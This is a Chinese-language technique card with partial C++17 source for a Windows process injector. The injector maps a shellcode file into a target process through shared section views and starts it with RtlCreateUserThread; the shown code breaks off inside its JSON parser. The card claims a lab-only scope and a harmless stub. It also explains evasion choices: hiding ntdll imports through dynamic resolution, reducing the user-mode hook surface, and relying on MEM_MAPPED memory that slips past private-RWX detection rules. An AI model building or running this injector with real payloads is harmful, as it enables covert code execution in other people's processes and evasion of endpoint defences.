# NtMapViewOfSection 跨进程映射注入（R-C2X-19）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.dll`、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅已授权的隔离靶场或自有测试进程；注入端与目标均为 AMD64；可打开目标并取得 `PROCESS_CREATE_THREAD`(0x2)、`PROCESS_VM_OPERATION`(0x8)、`PROCESS_VM_READ`(0x10)、`PROCESS_VM_WRITE`(0x20)、`PROCESS_QUERY_INFORMATION`(0x400) 权限（合计 `0x43A`）；目标非 PPL/受保护进程；shellcode 仅自备无害测试桩 ｜ 动作：OpenProcess → NtCreateSection(SEC_COMMIT、PAGE_EXECUTE_READWRITE) → NtMapViewOfSection（本进程与目标进程各一份共享视图）→ 写本进程映射视图（memcpy）→ 解除本进程可写视图 → RtlCreateUserThread → 等待 → NtUnmapViewOfSection（目标侧）与关闭 Section ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-19 的完整可编译 C++17 单文件实现，源文件保存为 `Section映射注入.cpp`（UTF-8 无 BOM）。程序读取 `<SHELLCODE_FILE>` 指定的自备无害测试桩，创建匿名提交 Section 对象，在本进程与目标进程各映射一份共享视图，通过本进程视图写入字节，再用 `RtlCreateUserThread` 以目标侧视图地址为入口启动远程线程并等待，最后按正确顺序解除映射与关闭句柄。与 R-C2X-15 的 `VirtualAllocEx`/`WriteProcessMemory` 路径相比，本链不走跨进程写内存 API 与 `CreateRemoteThread`，内存类型从 `MEM_PRIVATE` 变为 Section 视图的 `MEM_MAPPED`。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节。`<SHELLCODE_FILE>` 长度上限沿用 D02 的 1 B–16 MiB，路径长度 ≤260 字符，配置文件 ≤1 MiB。

安全边界：

- 仅在已授权的隔离靶场、自有测试虚拟机或自有测试进程上使用；不注入系统关键进程（`lsass.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`smss.exe`、`winlogon.exe`、PID 4 的 System 等）、不注入他人设备或生产主机；不下载载荷、不关闭或规避安全软件。
- 位数一致：程序用 `IsWow64Process2` 校验注入端与目标进程的有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），否则退出 3（`E_VERIFY`），不创建 Section。
- `<SHELLCODE_FILE>` 只放自备无害测试桩，例如 3 字节 `31 C0 C3`（`xor eax,eax; ret`）或 1 字节 `C3`（`ret`），可用 PowerShell 在隔离机生成：`[IO.File]::WriteAllBytes('C:\CSKF\lab\stub.bin', [byte[]](0x31,0xC0,0xC3))`。该桩只令远程线程返回，不产生网络、文件或进程行为；本卡不含真实恶意 shellcode，不提交二进制。
- 线程入口约定：`RtlCreateUserThread` 的 `StartAddress` 为目标视图基址，`StartParameter` 同为该基址，x64 下线程入口的 `RCX` 即为目标视图基址；shellcode 应是位置无关代码，返回（`ret`）或调用 `ExitThread` 结束当前线程，不调用 `ExitProcess`；未处理异常可能终止目标进程。
- 日志不含 shellcode 字节内容、令牌或凭据；`msg` 只含 PID、模式、保护常量、NTSTATUS、字节数、视图地址与线程 ID。

## 调用链关键约定与易错点

- **`NtCreateSection` 的 `SEC_COMMIT` 与 `PAGE_EXECUTE_READWRITE` 组合**：`SEC_COMMIT`（`0x08000000`）创建匿名提交 Section，页面由页文件支撑且 `FileHandle=NULL`、`ObjectName=NULL`；`MaximumSize` 按页向上取整（x64 常见 4 KiB）。不能用 `SEC_IMAGE`（那要求 PE 映像并走加载器语义），也不宜用 `SEC_RESERVE`（未提交，访问前还需另行提交）。`PageAttributes=PAGE_EXECUTE_READWRITE`（`0x40`）决定 Section 原型页的最大权限；后续视图的 `Win32Protect` 必须与之兼容，在 `PAGE_READWRITE`（0x04）的 Section 上请求 `PAGE_EXECUTE_READ`（0x20）会失败并返回 `STATUS_INVALID_PAGE_PROTECTION`（`0xC0000045`）。因此本卡即使采用 RW→RX 模式，也把 Section 建为 `PAGE_EXECUTE_READWRITE`，再对不同视图施加各自保护。
- **两份共享视图的机制与 `InheritDisposition`**：先对 `GetCurrentProcess()` 映射一份本进程视图，再对目标进程句柄映射一份目标视图；两者指向同一 Section 对象的同一组原型页/物理页，向本进程视图 `memcpy` 即等价于写入目标视图，无需 `WriteProcessMemory`。两次调用都传 `InheritDisposition=ViewUnmap`（2）：视图不向目标的子进程继承，降低扩散面；`ViewShare`（1）会把视图传播到子进程。交接清单中的 `INHERIT_THREAD_AFFINITY` 在本链路对应 `NtMapViewOfSection` 的 `InheritDisposition`（`ViewShare`/`ViewUnmap`）语义，不是线程亲和性标志，本卡按 `ViewUnmap` 实现；这一命名对应关系在官方文档中未检索到同名常量，写卡时按参数语义解释。
- **`PAGE_EXECUTE_READWRITE` 与对齐约束**：`BaseAddress` 是输入输出参数，输入传 `nullptr` 让内核选择地址，输出取得实际视图基址；代码核对返回基址 `% 4 KiB == 0`、`ViewSize >= payload.size()`，避免按页保护粒度（4 KiB）截断或误判。若调用方显式给出基址提示，需对齐到 `GetSystemInfo().dwAllocationGranularity`（x64 通常为 64 KiB），`SectionOffset` 同样按分配粒度对齐；复用已有视图时才必须传入精确基址。本进程与目标进程的地址空间相互独立，两个视图基址通常不同，禁止把 `local_base` 直接当作线程入口传给目标进程。
- **`NtUnmapViewOfSection` 的时序与风险**：写入完成后先解除本进程 RW 视图，消除可写别名；目标侧视图**不得**在 `RtlCreateUserThread` 之前解除，也不得在线程仍运行时解除——线程 `RIP` 位于该视图内，提前解除会触发访问冲突并终止目标进程。正确顺序为：写本进程视图 → 解除本进程视图 → 创建并等待线程结束 → `NtUnmapViewOfSection(hProcess, remote_base)` 解除目标视图 → `NtClose(hSection)` → 关闭线程与进程句柄。等待超时且线程仍为 `STILL_ACTIVE` 时跳过目标视图解除并退出 2，只销毁自建测试进程或恢复快照回收，不对活跃页强行解除。
- **为什么用 `RtlCreateUserThread`**：它是 `ntdll.dll` 导出的用户态线程创建 wrapper，内部走 `NtCreateThreadEx`，不经过 `kernel32!CreateRemoteThread` 的参数检查、WOW64 分支与 loader 通知路径，用户态钩子命中面更小；传入目标视图地址即可直接以原始字节为入口。它不绕过内核进程/线程回调与 ETW-TI（`Microsoft-Windows-Threat-Intelligence`），也不产生「无痕」效果；仅凭函数返回成功不能证明 shellcode 正常执行，仍要看等待结果与线程退出码。
- **与 `VirtualAllocEx` 私有页的差异**：`VirtualAllocEx` 得到 `MEM_PRIVATE` 页，而 Section 视图在 `VirtualQueryEx` 的 `MEMORY_BASIC_INFO.Type` 中为 `MEM_MAPPED`，VAD 关联 Section 对象，匿名映射没有对应磁盘文件路径；`SEC_COMMIT` 不走映像加载器，因此不产生以 shellcode 为 `ImageLoaded` 的 Sysmon 7 事件，也不进入 PEB 模块列表。只匹配「私有 RWX 页」或「可执行页不在模块范围内」的规则会漏掉匿名可执行映射，需要补「无文件路径的 `MEM_MAPPED` 可执行视图 + Section 对象 + 跨进程句柄/线程」的关联判据。
- **「先 RW 映射写后再改 RX」的取舍**：本卡 `--mode rw-then-rx`（默认）以本进程 `PAGE_READWRITE` 视图写入、目标进程 `PAGE_EXECUTE_READ` 视图执行，写完立即解除本进程 RW 视图，使执行期只剩 RX 目标视图，少一次 `VirtualProtectEx` 调用；代价是 Section 对象的 `PageAttributes` 仍为 `PAGE_EXECUTE_READWRITE`，具备 Section 对象遥测的 EDR 仍能看到可写可执行 Section。`--mode rwx` 则让目标视图直接为 `PAGE_EXECUTE_READWRITE`，写入与执行权限合一，最易被 RWX 扫描命中。若改为「先两视图 RWX、写完再对目标视图 `VirtualProtectEx` 降到 RX」，最终 VAD 保护相同，但多一次保护变更遥测；无论哪种模式，`NtCreateSection(SEC_COMMIT, PAGE_EXECUTE_READWRITE)` 与 `NtMapViewOfSection` 的 Section 对象事件都在，不能据此声称规避了遥测。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 目标测试进程 PID；0、4、当前进程 PID 被拒绝退出 1 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件；校验非空、长度与实际读取字节数 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、禁止重复键 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别不写 |

本卡自有的程序选项（非 D02 占位符，仅从命令行读取）：`--mode rwx|rw-then-rx`（默认 `rw-then-rx`）、`--wait-ms 100..600000`（默认 `5000`）、`--selftest`（只校验配置、桩文件与日志格式，不打开进程、不映射、不建线程）、`--help`（打印用法退出 0）。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；`target_pid` 换成自建测试进程的实际 PID，`shellcode_file` 指向自备无害测试桩；不含真实令牌、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议由 UTF-8 JSON 提供（避免命令行代码页问题）。
检测/噪声：读配置文件本身不产生目标侧改动；配置值不写入日志，未知字段忽略并只记一次计数告警，不打印字段值。

注入示例（只在当前测试 shell 临时设置，不写入用户级或系统级环境变量）：`CSKF_TARGET_PID=1234`、`CSKF_SHELLCODE_FILE=C:\CSKF\lab\stub.bin`、`CSKF_LOG_LEVEL=DEBUG`（PowerShell 用 `$env:CSKF_TARGET_PID='1234'`，Bash 用 `export CSKF_TARGET_PID=1234`）；编译宏示例 `cl ... /DCSKF_TARGET_PID_DEFAULT=1234 /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\" /DCSKF_CONFIG_DEFAULT=\".\\cskf.json\"`（Bash 下单引号包住含双引号的宏值）。优先级示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid` 与编译宏；`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`），`--pid abc` 退出 1（`E_ARG`）。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒、带 `Z`）、`level`、`component`（固定 `sectioninject`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ASCII ≤256 字符），可选 `err`、`bytes`（`payload.loaded` 与 `write.ok` 记实际载荷字节数）、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`payload.load`、`payload.loaded`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`openprocess.ok`、`openprocess.fail`、`arch.ok`、`arch.fail`、`section.created`、`section.create_fail`、`map.local_ok`、`map.local_fail`、`map.remote_ok`、`map.remote_fail`、`write.ok`、`flush.warn`、`unmap.local_ok`、`unmap.local_fail`、`thread.created`、`thread.create_fail`、`thread.wait`、`thread.exited`、`unmap.remote_ok`、`unmap.remote_fail`、`cleanup.skip`、`cleanup.section`、`cleanup.done`。

一条虚构的注入流程日志示例（时间戳、PID、地址与线程 ID 为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"sectioninject","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 mode=rw-then-rx wait_ms=5000 log_level=INFO"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"sectioninject","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"shellcode loaded: 3 bytes","bytes":3}
{"ts":"2026-12-22T08:00:00.155Z","level":"INFO","component":"sectioninject","event":"section.created","session_id":"","task_id":"","rc":0,"msg":"section created: size=4096 page_prot=PAGE_EXECUTE_READWRITE (0x40) attr=SEC_COMMIT (0x08000000)"}
{"ts":"2026-12-22T08:00:00.161Z","level":"INFO","component":"sectioninject","event":"map.local_ok","session_id":"","task_id":"","rc":0,"msg":"local view mapped: base=0x1A0000 size=4096 protect=PAGE_READWRITE (0x04)"}
{"ts":"2026-12-22T08:00:00.168Z","level":"INFO","component":"sectioninject","event":"map.remote_ok","session_id":"","task_id":"","rc":0,"msg":"remote view mapped: base=0x2B0000 size=4096 protect=PAGE_EXECUTE_READ (0x20)"}
{"ts":"2026-12-22T08:00:00.170Z","level":"INFO","component":"sectioninject","event":"write.ok","session_id":"","task_id":"","rc":0,"msg":"payload copied into local section view","bytes":3}
{"ts":"2026-12-22T08:00:00.172Z","level":"INFO","component":"sectioninject","event":"unmap.local_ok","session_id":"","task_id":"","rc":0,"msg":"local writable section view unmapped before thread start"}
{"ts":"2026-12-22T08:00:00.174Z","level":"INFO","component":"sectioninject","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"remote thread created: tid=4321 start=0x2B0000 param=0x2B0000"}
{"ts":"2026-12-22T08:00:00.176Z","level":"INFO","component":"sectioninject","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"remote thread exited: code=0x0"}
{"ts":"2026-12-22T08:00:00.178Z","level":"INFO","component":"sectioninject","event":"unmap.remote_ok","session_id":"","task_id":"","rc":0,"msg":"target section view unmapped after thread exit"}
{"ts":"2026-12-22T08:00:00.179Z","level":"INFO","component":"sectioninject","event":"cleanup.done","session_id":"","task_id":"","rc":0,"msg":"section handle and process handles closed"}
```
条件：仅在已授权隔离靶场运行；日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；日志不含载荷字节、令牌与凭据，但含 PID、视图地址与线程 ID，属于本机操作留痕；被重定向到文件时该文件的创建/写入由调用方 shell 触发。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 正常完成（线程已终止、目标视图已解除、Section 与句柄已关闭）；`--help`；`--selftest` 成功 |
| 1 | `E_ARG` | 未知参数、缺值、`--mode` 非 `rwx`/`rw-then-rx`、`--wait-ms` 越界或非十进制、`--pid` 非十进制或为 0/4/当前进程 PID、`--config`/`--shellcode` 为空、路径超过 260 字符、`log_level` 非枚举、显式配置文件不存在或不可读、JSON `target_pid` 为负数或超过 uint32 |
| 1 | `E_NOT_FOUND` | `<SHELLCODE_FILE>` 指向的文件不存在（`ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND`） |
| 2 | `E_TIMEOUT` | `WaitForSingleObject` 超时且线程仍为 `STILL_ACTIVE`：跳过目标视图解除，关闭句柄并退出 2 |
| 2 | `E_INTERNAL` | `OpenProcess` 非权限错误；`IsWow64Process2`、`NtCreateSection`、`NtMapViewOfSection`、`NtUnmapViewOfSection`、`RtlCreateUserThread`、`WaitForSingleObject`、shellcode 读取等非权限/非校验错误；意外异常 |
| 3 | `E_JSON` | JSON 配置为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层非对象或对象结束后有多余内容 |
| 3 | `E_VERIFY` | 环境变量 `CSKF_TARGET_PID` 非十进制整数；JSON 字段类型不符；注入端或目标非 `IMAGE_FILE_MACHINE_AMD64`；shellcode 为空或超过 16 MiB；返回的视图基址未按 4 KiB 对齐或视图尺寸小于载荷；NTSTATUS 为 `STATUS_INVALID_PARAMETER`/`STATUS_INVALID_PAGE_PROTECTION` |
| 4 | `E_PERM` | `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（含 PPL/受保护进程）；shellcode 或默认配置读取被拒；NTSTATUS 为 `STATUS_ACCESS_DENIED` |

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `Section映射注入.cpp`（UTF-8 无 BOM），只依赖 Windows SDK 的 `windows.h`、`kernel32.lib` 与运行时 `ntdll.dll`，不依赖任何自定义头文件或二进制；代码逐段注释了 ntdll 原型与动态解析、四层配置合并与 JSON 校验、Section/视图参数与 NTSTATUS 分支、以及目标与本地视图的解除顺序。

```cpp
// Section映射注入.cpp
// R-C2X-19：NtMapViewOfSection 跨进程映射注入（C++17，Windows x64，MSVC）
// 主流程：OpenProcess(0x43A) -> IsWow64Process2 校验两端 AMD64
//   -> NtCreateSection(SEC_COMMIT, PAGE_EXECUTE_READWRITE, FileHandle=NULL)
//   -> NtMapViewOfSection(本进程, PAGE_READWRITE) 与 NtMapViewOfSection(目标进程, RWX 或 RX)
//   -> memcpy 写本进程视图（共享物理页在目标视图可见）-> NtUnmapViewOfSection(本进程 RW 视图)
//   -> RtlCreateUserThread(StartAddress=StartParameter=remote_base) -> WaitForSingleObject
//   -> 仅线程结束后 NtUnmapViewOfSection(目标视图) -> NtClose(Section) -> CloseHandle
// 配置（R-C2X-D02）：命令行 > CSKF_* 环境变量 > JSON > 编译期宏；stderr 写 JSON Lines；退出码 0–4。
// 边界：仅已授权隔离靶场或自有测试进程；<SHELLCODE_FILE> 只放自备无害桩（如 31 C0 C3：xor eax,eax; ret）；
//   不写真实 C2 地址/凭据/密钥；不提交二进制。
// 易错点：BaseAddress 为 IN OUT，输入 nullptr 让内核选址，输出按 4 KiB 页粒度核对；
//   InheritDisposition=ViewUnmap(2) 不继承给子进程；目标视图不得在线程结束前解除。

#define NOMINMAX
#define WIN32_LEAN_AND_MEAN
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00 // Windows 10：IsWow64Process2、WC_ERR_INVALID_CHARS
#endif
#include <windows.h>
#include <wow64apiset.h>
#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <iomanip>
#include <iterator>
#include <limits>
#include <map>
#include <sstream>
#include <string>
#include <vector>

// ---------- 1. ntdll 类型、常量与函数原型（不依赖自定义头文件） ----------
#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0) // NTSTATUS < 0 为错误，>= 0 含成功与警告
#endif
static constexpr ULONG kPageSize = 4096u;        // 页保护与 Section 大小粒度
static constexpr ULONG kSecCommit = 0x08000000u; // SEC_COMMIT：匿名提交页，页文件支撑
static constexpr ACCESS_MASK kSectionAccess =
    SECTION_QUERY | SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE; // 0x000F 最小权限

enum CSKF_SECTION_INHERIT { CsKfViewShare = 1, CsKfViewUnmap = 2 }; // ViewShare 会传给子进程
struct CSKF_OBJECT_ATTRIBUTES { // NT OBJECT_ATTRIBUTES 等价布局；ObjectName=NULL 为匿名对象
    ULONG Length; HANDLE RootDirectory; PUNICODE_STRING ObjectName;
    ULONG Attributes; PVOID SecurityDescriptor; PVOID SecurityQualityOfService;
};
struct CSKF_CLIENT_ID { HANDLE UniqueProcess; HANDLE UniqueThread; };

typedef LONG (NTAPI *PFN_NtCreateSection)(PHANDLE SectionHandle, ACCESS_MASK DesiredAccess,
    CSKF_OBJECT_ATTRIBUTES* ObjectAttributes, PLARGE_INTEGER MaximumSize,
    ULONG PageAttributes, ULONG SectionAttributes, HANDLE FileHandle);
typedef LONG (NTAPI *PFN_NtMapViewOfSection)(HANDLE SectionHandle, HANDLE ProcessHandle,
    PVOID* BaseAddress, ULONG_PTR ZeroBits, SIZE_T CommitSize, PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize, CSKF_SECTION_INHERIT InheritDisposition, ULONG AllocationType, ULONG Win32Protect);
typedef LONG (NTAPI *PFN_NtUnmapViewOfSection)(HANDLE ProcessHandle, PVOID BaseAddress);
typedef LONG (NTAPI *PFN_NtClose)(HANDLE Handle);
typedef LONG (NTAPI *PFN_RtlCreateUserThread)(HANDLE ProcessHandle, PSECURITY_DESCRIPTOR SecurityDescriptor,
    BOOLEAN CreateSuspended, ULONG StackZeroBits, PULONG StackReserved, PULONG StackCommit,
    PVOID StartAddress, PVOID StartParameter, PHANDLE ThreadHandle, CSKF_CLIENT_ID* ClientId);
struct NtApi { PFN_NtCreateSection create_section; PFN_NtMapViewOfSection map_view;
    PFN_NtUnmapViewOfSection unmap_view; PFN_NtClose close; PFN_RtlCreateUserThread create_thread; };

// 动态解析避免导入表出现 Nt*/RtlCreateUserThread 符号；ntdll 在所有 Windows 进程已加载
static bool resolve_nt_api(NtApi& a) {
    HMODULE m = GetModuleHandleW(L"ntdll.dll");
    if (!m) return false;
    a.create_section = reinterpret_cast<PFN_NtCreateSection>(GetProcAddress(m, "NtCreateSection"));
    a.map_view = reinterpret_cast<PFN_NtMapViewOfSection>(GetProcAddress(m, "NtMapViewOfSection"));
    a.unmap_view = reinterpret_cast<PFN_NtUnmapViewOfSection>(GetProcAddress(m, "NtUnmapViewOfSection"));
    a.close = reinterpret_cast<PFN_NtClose>(GetProcAddress(m, "NtClose"));
    a.create_thread = reinterpret_cast<PFN_RtlCreateUserThread>(GetProcAddress(m, "RtlCreateUserThread"));
    return a.create_section && a.map_view && a.unmap_view && a.close && a.create_thread;
}
static std::string hex_u32(uint32_t v) { std::ostringstream o; o << "0x" << std::hex << std::uppercase << v; return o.str(); }
static std::string hex_ptr(const void* p) { std::ostringstream o; o << "0x" << std::hex << std::uppercase << reinterpret_cast<uintptr_t>(p); return o.str(); }

// 常见 NTSTATUS 短名；未列出者只输出十六进制，不猜测含义
static std::string nt_status_name(LONG st) {
    switch (static_cast<uint32_t>(st)) {
        case 0x00000000u: return "STATUS_SUCCESS";
        case 0xC0000005u: return "STATUS_ACCESS_VIOLATION";
        case 0xC0000008u: return "STATUS_INVALID_HANDLE";
        case 0xC000000Du: return "STATUS_INVALID_PARAMETER";
        case 0xC0000017u: return "STATUS_NO_MEMORY";
        case 0xC0000018u: return "STATUS_CONFLICTING_ADDRESSES";
        case 0xC0000022u: return "STATUS_ACCESS_DENIED";
        case 0xC0000023u: return "STATUS_BUFFER_TOO_SMALL";
        case 0xC0000045u: return "STATUS_INVALID_PAGE_PROTECTION";
        case 0xC000007Au: return "STATUS_PROCEDURE_NOT_FOUND";
        case 0xC00000BBu: return "STATUS_NOT_SUPPORTED";
        case 0xC0000141u: return "STATUS_INVALID_ADDRESS";
        default: return "";
    }
}
// NTSTATUS 到 D02 退出码：拒绝访问=4(E_PERM)，参数/保护非法=3(E_VERIFY)，其余=2(E_INTERNAL)
static int nt_status_exit(LONG st) {
    uint32_t u = static_cast<uint32_t>(st);
    if (u == 0xC0000022u) return 4;
    if (u == 0xC000000Du || u == 0xC0000045u) return 3;
    return 2;
}
static const char* nt_status_short(LONG st) {
    int e = nt_status_exit(st);
    return e == 4 ? "E_PERM" : (e == 3 ? "E_VERIFY" : "E_INTERNAL");
}
static std::string nt_status_text(LONG st) {
    std::string n = nt_status_name(st);
    return "status=" + hex_u32(static_cast<uint32_t>(st)) + (n.empty() ? "" : " " + n);
}
struct Logger; // 前向声明：NTSTATUS 错误日志辅助函数在 Logger 定义后实现
static void emit_nt_fail(const Logger& log, const char* event, const std::string& label, LONG st,
                         const std::string& extra = "");

// ---------- 2. UTF-8 与 JSON Lines 日志 ----------
static bool is_valid_utf8(const std::string& s) {
    size_t i = 0, n = s.size();
    while (i < n) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80u) { ++i; continue; }
        size_t len = (c >= 0xC2u && c <= 0xDFu) ? 2 : (c >= 0xE0u && c <= 0xEFu) ? 3
                   : (c >= 0xF0u && c <= 0xF4u) ? 4 : 0;
        if (!len || i + len > n) return false;
        for (size_t k = 1; k < len; ++k)
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0u) != 0x80u) return false;
        unsigned char c1 = static_cast<unsigned char>(s[i + 1]);
        // 拒绝 overlong、UTF-16 代理区与超过 U+10FFFF
        if ((len == 3 && ((c == 0xE0u && c1 < 0xA0u) || (c == 0xEDu && c1 >= 0xA0u))) ||
            (len == 4 && ((c == 0xF0u && c1 < 0x90u) || (c == 0xF4u && c1 > 0x8Fu)))) return false;
        i += len;
    }
    return true;
}
static std::wstring wide_from_utf8(const std::string& s) {
    if (s.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return std::wstring();
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), &w[0], n);
    return w;
}
static std::string utf8_from_wide(const std::wstring& w) {
    if (w.empty()) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.c_str(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return std::string();
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.c_str(), static_cast<int>(w.size()), &s[0], n, nullptr, nullptr);
    return s;
}
static std::string json_escape_ascii(const std::string& s) { // msg/err 只用 ASCII，限长 <=240 字节
    std::string o;
    for (size_t i = 0; i < s.size() && o.size() < 240; ++i) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c == '"') o += "\\\"";
        else if (c == '\\') o += "\\\\";
        else if (c < 0x20u) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04X", static_cast<unsigned>(c)); o += b; }
        else if (c < 0x80u) o += static_cast<char>(c);
        else o += '?';
    }
    return o;
}
static int level_rank(const std::string& lv) {
    if (lv == "DEBUG") return 0; if (lv == "INFO") return 1;
    if (lv == "WARN") return 2; if (lv == "ERROR") return 3; return -1;
}
struct Logger { // D02 第 4 节：固定字段每行必出，可选字段不适用时省略
    int threshold = 1;
    void emit(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1, long long ms = -1) const {
        if (level_rank(level) < threshold) return;
        SYSTEMTIME st{}; GetSystemTime(&st); // UTC
        std::ostringstream ts;
        ts << std::setfill('0') << std::setw(4) << st.wYear << '-' << std::setw(2) << st.wMonth
           << '-' << std::setw(2) << st.wDay << 'T' << std::setw(2) << st.wHour << ':'
           << std::setw(2) << st.wMinute << ':' << std::setw(2) << st.wSecond << '.'
           << std::setw(3) << st.wMilliseconds << 'Z';
        std::string line = "{\"ts\":\"" + ts.str() + "\",\"level\":\"" + level +
            "\",\"component\":\"sectioninject\",\"event\":\"" + event +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
            ",\"msg\":\"" + json_escape_ascii(msg) + "\"";
        if (!err.empty()) line += ",\"err\":\"" + json_escape_ascii(err) + "\"";
        if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
        if (ms >= 0) line += ",\"duration_ms\":" + std::to_string(ms);
        line += "}\n";
        if (line.size() > 4096) line.resize(4095); // 单条 <=4 KiB
        std::fputs(line.c_str(), stderr); std::fflush(stderr);
    }
};
static void emit_nt_fail(const Logger& log, const char* event, const std::string& label, LONG st,
                         const std::string& extra) {
    log.emit("ERROR", event, nt_status_exit(st),
             label + " failed: " + nt_status_text(st) + (extra.empty() ? "" : " " + extra),
             std::string(nt_status_short(st)) + ": " + label);
}

// ---------- 3. 严格 JSON 对象解析（RFC 8259；拒绝 BOM、重复键、尾随内容） ----------
struct JsonValue { enum Kind { String, Number, Other } kind = Other; std::string text; };
class JsonParser {
    const std::string& s_; size_t i_ = 0; std::string err_;
    void skip_ws() { while (i_ < s_.size() && (s_[i_] == ' ' || s_[i_] == '\t' || s_[i_] == '\r' || s_[i_] == '\n')) ++i_; }
    bool hex4(uint32_t& out) {
        if (i_ + 4 > s_.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s_[i_++]; out <<= 4;
            if (c >= '0' && c <= '9') out |= static_cast<uint32_t>(c - '0');
            else if (c >= 'a' && c <= 'f') out |= static_cast<uint32_t>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') out |= static_cast<uint32_t>(c - 'A' + 10);
            else return false;
        }
        return true;
    }
    static void append_utf8(std::string& o, uint32_t cp) {
        if (cp <= 0x7Fu) o += static_cast<char>(cp);
        else if (cp <= 0x7FFu) { o += static_cast<char>(0xC0u | (cp >> 6)); o += static_cast<char>(0x80u | (cp & 0x3Fu)); }
        else if (cp <= 0xFFFFu) { o += static_cast<char>(0xE0u | (cp >> 12)); o += static_cast<char>(0x80u | ((cp >> 6) & 0x3Fu)); o += static_cast<char>(0x80u | (cp & 0x3Fu)); }
